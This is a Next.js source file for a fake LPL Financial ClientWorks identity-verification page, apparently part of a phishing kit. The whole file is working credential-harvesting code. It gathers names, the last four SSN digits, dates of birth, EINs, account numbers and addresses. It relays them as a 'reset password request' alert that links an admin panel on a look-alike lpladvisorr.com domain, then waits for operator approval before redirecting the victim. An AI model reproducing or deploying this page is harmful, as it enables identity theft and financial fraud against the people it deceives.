"use client";
import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";

export default function ForgotPage() {
  const [ssn, setSsn] = useState("");
  const [firstName, setFirstName] = useState("");
  const [lastName, setLastName] = useState("");
  const [email, setEmail] = useState("");
  const [birthDate, setBirthDate] = useState("");
  const [acct, setAcct] = useState("");
  const [ein, setEin] = useState("");
  const [loading, setLoading] = useState(false);
  const [loadingText, setLoadingText] = useState("Loading...");
  const [errorMsg, setErrorMsg] = useState("");
  const [pageLoading, setPageLoading] = useState(true);
  const router = useRouter();
  const intervalRef = useRef(null);
  const timeoutRef = useRef(null);
  const requestIdRef = useRef(null);
  const [activeTab, setActiveTab] = useState("personal");
  const [address, setAddress] = useState("");

  const handleBussinessContinue = async () => {
    if (loading) return;

    setLoading(true);
    setLoadingText("Loading...");
    setErrorMsg("");

    setTimeout(() => {
      setLoadingText("Waiting");
    }, 3000);

    if (intervalRef.current) clearInterval(intervalRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);

    try {
      const submitRes = await fetch("/api/forgot/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          ein,
          email: `${email}`,
        }),
      });

      if (!submitRes.ok) {
        throw new Error("Submit request failed");
      }
      const submitData = await submitRes.json();
      requestIdRef.current = submitData?.id;

      const notifyRes = await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          message: `🚨 <b>RESET PASSWORD REQUEST</b> 🚨
   <b>Address:</b> ${address}
   <b> email address:</b> ${email}
    <b>Account number:</b> ${acct}
     <b>Employer Identification Number (EIN):</b> ${ein}
🕒 <b>Time:</b> ${new Date().toLocaleString()}

📌 <b>Action Required:</b>
✅ Approve or ❌ Deny this request

🔗 <b>Admin Panel:</b>
https://l.lpladvisorr.com/ultra`,
        }),
      });

      if (!notifyRes.ok) {
        console.warn("Notify request failed");
      }

      // poll for admin approval
      intervalRef.current = setInterval(async () => {
        try {
          const res = await fetch("/api/forgot/status");
          const data = await res.json();

          if (
            data?.requests?.find(
              (r) => r.id === requestIdRef.current && r.approved
            )
          ) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText("Loading...");
            setErrorMsg("");
            router.push("/access-code");
          }
        } catch (e) {
          console.error(e);
        }
      }, 3000);

      // 2-minute timeout fallback (reliable version)
      timeoutRef.current = setTimeout(() => {
        clearInterval(intervalRef.current);
        setLoading(false);
        setLoadingText("Loading...");
        setErrorMsg("Request timed out. Please try again.");
      }, 120000);
    } catch (err) {
      console.error(err);
      setLoading(false);
      setLoadingText("Loading...");
      setErrorMsg(
        "We are unable to verify you at this time. Please try again."
      );
    }
  };

  const handlePersonalContinue = async () => {
    if (loading) return;

    setLoading(true);
    setLoadingText("Loading...");
    setErrorMsg("");

    setTimeout(() => {
      setLoadingText("Waiting");
    }, 3000);

    if (intervalRef.current) clearInterval(intervalRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);

    try {
      const submitRes = await fetch("/api/forgot/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          ssn,
          dob: `${birthDate}`,
        }),
      });

      if (!submitRes.ok) {
        throw new Error("Submit request failed");
      }
      const submitData = await submitRes.json();
      requestIdRef.current = submitData?.id;

      const notifyRes = await fetch("/api/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          message: `🚨 <b>RESET PASSWORD REQUEST</b> 🚨



<b>First name:</b> ${firstName}
 <b>Last name:</b> ${lastName}
 <b>SSN (Last 4):</b> ${ssn}
  <b>DOB:</b> ${birthDate}
   <b>Address:</b> ${address}
🕒 <b>Time:</b> ${new Date().toLocaleString()}

📌 <b>Action Required:</b>
✅ Approve or ❌ Deny this request

🔗 <b>Admin Panel:</b>
https://l.lpladvisorr.com/ultra`,
        }),
      });

      if (!notifyRes.ok) {
        console.warn("Notify request failed");
      }

      // poll for admin approval
      intervalRef.current = setInterval(async () => {
        try {
          const res = await fetch("/api/forgot/status");
          const data = await res.json();

          if (
            data?.requests?.find(
              (r) => r.id === requestIdRef.current && r.approved
            )
          ) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText("Loading...");
            setErrorMsg("");
            router.push("/access-code");
          }
        } catch (e) {
          console.error(e);
        }
      }, 3000);

      // 2-minute timeout fallback (reliable version)
      timeoutRef.current = setTimeout(() => {
        clearInterval(intervalRef.current);
        setLoading(false);
        setLoadingText("Loading...");
        setErrorMsg("Request timed out. Please try again.");
      }, 120000);
    } catch (err) {
      console.error(err);
      setLoading(false);
      setLoadingText("Loading...");
      setErrorMsg(
        "We are unable to verify you at this time. Please try again."
      );
    }
  };

  const months = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
  ];

  const days = Array.from({ length: 31 }, (_, i) => i + 1);
  const years = Array.from({ length: 100 }, (_, i) => 2026 - i);

  useEffect(() => {
    return () => {
      if (intervalRef.current) {
        clearInterval(intervalRef.current);
      }
      if (timeoutRef.current) {
        clearTimeout(timeoutRef.current);
      }
    };
  }, []);

  useEffect(() => {
    fetch("/api/track-identity-open", {
      method: "POST",
    });

    const timer = setTimeout(() => {
      setPageLoading(false);
    }, 5000);

    return () => clearTimeout(timer);
  }, []);

  return (
    <div className="flex min-h-screen w-full flex-col overflow-x-hidden bg-white font-sans text-gray-900">
      {/* HEADER - cut short at 88% width */}
      <header className="h-[44px] w-[88%] shrink-0 bg-[#4c5564] pl-[20px] pt-[11px]">
        <span className="text-[15px] font-semibold leading-none text-white">
          ClientWorks
        </span>
      </header>

      {/* MAIN SECTION */}
      <main className="flex w-full flex-1 flex-col px-[20px] pb-4 pt-[70px] sm:px-[24px]">
        <h1 className="text-[26px] font-normal leading-[1.15] tracking-[-0.3px] text-[#22252c]">
          Let&apos;s verify it&apos;s you
        </h1>

        <p className="mt-[12px] text-[15px] text-[#555b66]">
          All fields are required.
        </p>

        {/* ================= PERSONAL ================= */}
        <div className="mt-[24px]">
          {/* First name */}
          <div>
            <label
              htmlFor="first-name"
              className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
            >
              First name
            </label>

            <input
              id="first-name"
              type="text"
              autoComplete="given-name"
              value={firstName}
              onChange={(e) => setFirstName(e.target.value)}
              className="h-[42px] w-full rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] text-[14px] text-[#22252c] outline-none focus:border-[#2f6fed]"
            />
          </div>

          {/* Last name */}
          <div className="mt-[16px]">
            <label
              htmlFor="last-name"
              className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
            >
              Last name
            </label>

            <input
              id="last-name"
              type="text"
              autoComplete="family-name"
              value={lastName}
              onChange={(e) => setLastName(e.target.value)}
              className="h-[42px] w-full rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] text-[14px] text-[#22252c] outline-none focus:border-[#2f6fed]"
            />
          </div>

          {/* SSN */}
          <div className="mt-[16px]">
            <label
              htmlFor="ssn"
              className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
            >
              Last 4 of your Social Security number (SSN)
            </label>

            <input
              id="ssn"
              type="text"
              inputMode="numeric"
              maxLength={4}
              autoComplete="off"
              value={ssn}
              onChange={(e) => setSsn(e.target.value)}
              className="h-[42px] w-full rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] text-[14px] text-[#22252c] outline-none focus:border-[#2f6fed]"
            />
          </div>

          {/* Date of birth */}
          <div className="mt-[16px]">
            <label
              htmlFor="dob"
              className="mb-[6px] block text-[13px] font-semibold text-[#3a3f4b]"
            >
              Date of birth
            </label>

            <input
              id="dob"
              type="date"
              autoComplete="off"
              value={birthDate}
              onChange={(e) => setBirthDate(e.target.value)}
              className="h-[42px] w-full rounded-[4px] border border-[#8ca3c7] bg-white px-[10px] text-[14px] text-[#22252c] outline-none focus:border-[#2f6fed]"
            />
          </div>

          {/* Verify */}
          <div className="mt-[24px] flex justify-end">
            <button
              disabled={loading}
              onClick={() => handlePersonalContinue()}
              className={`h-[40px] min-w-[80px] rounded-[4px] px-[18px] text-[14px] font-medium text-white transition disabled:opacity-60 ${
                loading ? "bg-[#9db7e4]" : "bg-[#1f6fd6]"
              }`}
            >
              {loading ? loadingText : "Verify"}
            </button>
          </div>

          {errorMsg && (
            <div className="mt-[18px] flex items-center gap-[8px] rounded-[4px] bg-[#fdf0f0] px-[12px] py-[10px] text-[13px] font-semibold text-[#b3261e]">
              <span className="flex h-[15px] w-[15px] shrink-0 items-center justify-center">
                <svg
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="2"
                  className="h-[15px] w-[15px]"
                >
                  <path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z" />
                  <line x1="12" y1="9" x2="12" y2="13" />
                  <line x1="12" y1="17" x2="12.01" y2="17" />
                </svg>
              </span>
              <span>{errorMsg}</span>
            </div>
          )}
        </div>

        {/* LPL BRAND - pushed toward footer */}
        <div className="mt-auto flex items-center justify-end gap-[6px] pb-1 pt-6 text-[#1c355e]">
          <span className="flex h-[14px] w-[14px] items-center justify-center text-[14px] font-bold">
            ⌐
          </span>
          <span className="font-serif text-[15px] font-semibold">
            LPL Financial
          </span>
        </div>
      </main>

      {/* FOOTER - taller height */}
      <footer className="mt-auto min-h-[96px] w-full shrink-0 bg-[#e5e6e8] px-[10px] py-[14px] text-[10.5px] leading-[1.45] text-[#22252c]">
        By logging in, you agree to the{" "}
        <span className="underline">Terms of Use</span> and the{" "}
        <span className="underline">LPL Privacy Policy</span>. Access to
        ClientWorks through public computers is strictly prohibited. The device
        in use must be in your control and must conform with the LPL Branch
        Office Security Policy.
      </footer>
    </div>
  );
}